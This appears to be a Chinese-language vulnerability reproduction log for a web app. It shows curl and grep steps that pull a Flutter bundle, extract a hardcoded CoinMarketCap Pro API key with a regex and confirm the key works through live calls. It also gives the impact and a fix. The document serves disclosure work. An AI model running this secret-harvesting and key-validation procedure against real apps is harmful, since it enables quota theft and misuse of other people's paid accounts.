### 复现记录（2026-11-12 19:37–19:51 UTC，curl --noproxy '*' 直连，Windows 执行机）

# 1) Firebase Web 配置公开可取（无需认证）
$ curl -sk https://moonex-app.web.app/firebase-messaging-sw.js
HTTP/2 200
firebase.initializeApp({
  apiKey: '<REDACTED_FIREBASE_WEB_APIKEY>',
  authDomain: 'moonex-app.firebaseapp.com',
  projectId: 'moonex-app',
  storageBucket: 'moonex-app.firebasestorage.app',
  messagingSenderId: '602615931892',
  appId: '1:602615931892:web:99e28478cb590fa8290fa1',
  measurementId: 'G-WFW41N0ZTF'
});
# 说明：Firebase Web apiKey 本身设计为可公开（不是秘密），单此一项不构成高危；
#       真正的秘密是下面 CMC Pro key。

# 2) 第三方 API Key 硬编码在 Flutter 主包（dart2js 只做混淆不做加密）
$ curl -sk -o main.dart.js https://moonex-app.web.app/main.dart.js
$ ls -l main.dart.js            # 5927187 bytes
$ grep -aoE '[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}' main.dart.js | sort -u
<REDACTED_CMC_PRO_KEY>
$ grep -aoE 'X-CMC_PRO_API_KEY' main.dart.js | head
X-CMC_PRO_API_KEY
$ grep -ao '<REDACTED_CMC_PRO_KEY>.\{0,160\}' main.dart.js | head -1
<REDACTED_CMC_PRO_KEY>","A.clG("https://pro-api.coinmarketcap.com/v1",m,A.l(["X-CMC_PRO_API_KEY",<REDACTED_CMC_PRO_KEY>,...
# 判据：UUID 形态常量 + 紧邻 X-CMC_PRO_API_KEY 头名 + pro-api.coinmarketcap.com 基址，三者同处一段即成立

# 3) 验活（关键一步：只报"泄露"不验活 = 低价值结论）
$ curl -sk -H "X-CMC_PRO_API_KEY: <REDACTED_CMC_PRO_KEY>" -H "Accept: application/json" \
       https://pro-api.coinmarketcap.com/v1/key/info
HTTP/2 200
{"data":{"plan":{"credit_limit_monthly":15000,"rate_limit_minute":50},
         "usage":{"current_minute":{"requests_made":2,"requests_left":48},
                  "current_day":{"credits_used":1},
                  "current_month":{"credits_used":1,"credits_left":14999}}}}
# 判据：200 + plan.credit_limit_monthly 有值 ⇒ key 真实有效，可消耗该账号配额

# 4) 阴性对照（排除"任何字符串都返回 200"的误判）
$ curl -sk -H "X-CMC_PRO_API_KEY: 00000000-0000-0000-0000-000000000000" \
       https://pro-api.coinmarketcap.com/v1/key/info
HTTP/2 401
{"error_code":1001,"error_message":"This API Key is invalid."}

# 5) 实调用验证（证明不只 key/info 可读）
$ curl -sk -H "X-CMC_PRO_API_KEY: <REDACTED_CMC_PRO_KEY>" \
       "https://pro-api.coinmarketcap.com/v1/cryptocurrency/listings/latest?limit=1"
HTTP/2 200   # 返回实时行情

# 6) Firebase 侧边界（避免夸大）
#    identitytoolkit recaptchaParams → 200（projectNumber 551503664846）
#    Firestore 直读 users / policies → 403 PERMISSION_DENIED（规则已收紧）
#    ⇒ 结论：Firebase 配置泄露本身不可直接读库；可用的只有 CMC 配额盗用

### 影响与边界
- 可用：任何人下载公开主包即可提取 key，以目标账号身份消耗 15000 credits/月（按 CMC 计费即直接经济损失 + 造成目标业务限流）
- 不可用（已证否）：Firestore 直读数据、Firebase 项目接管
- 修复：key 应移出客户端（服务端代理 + 域名/配额限制），并轮换已泄露 key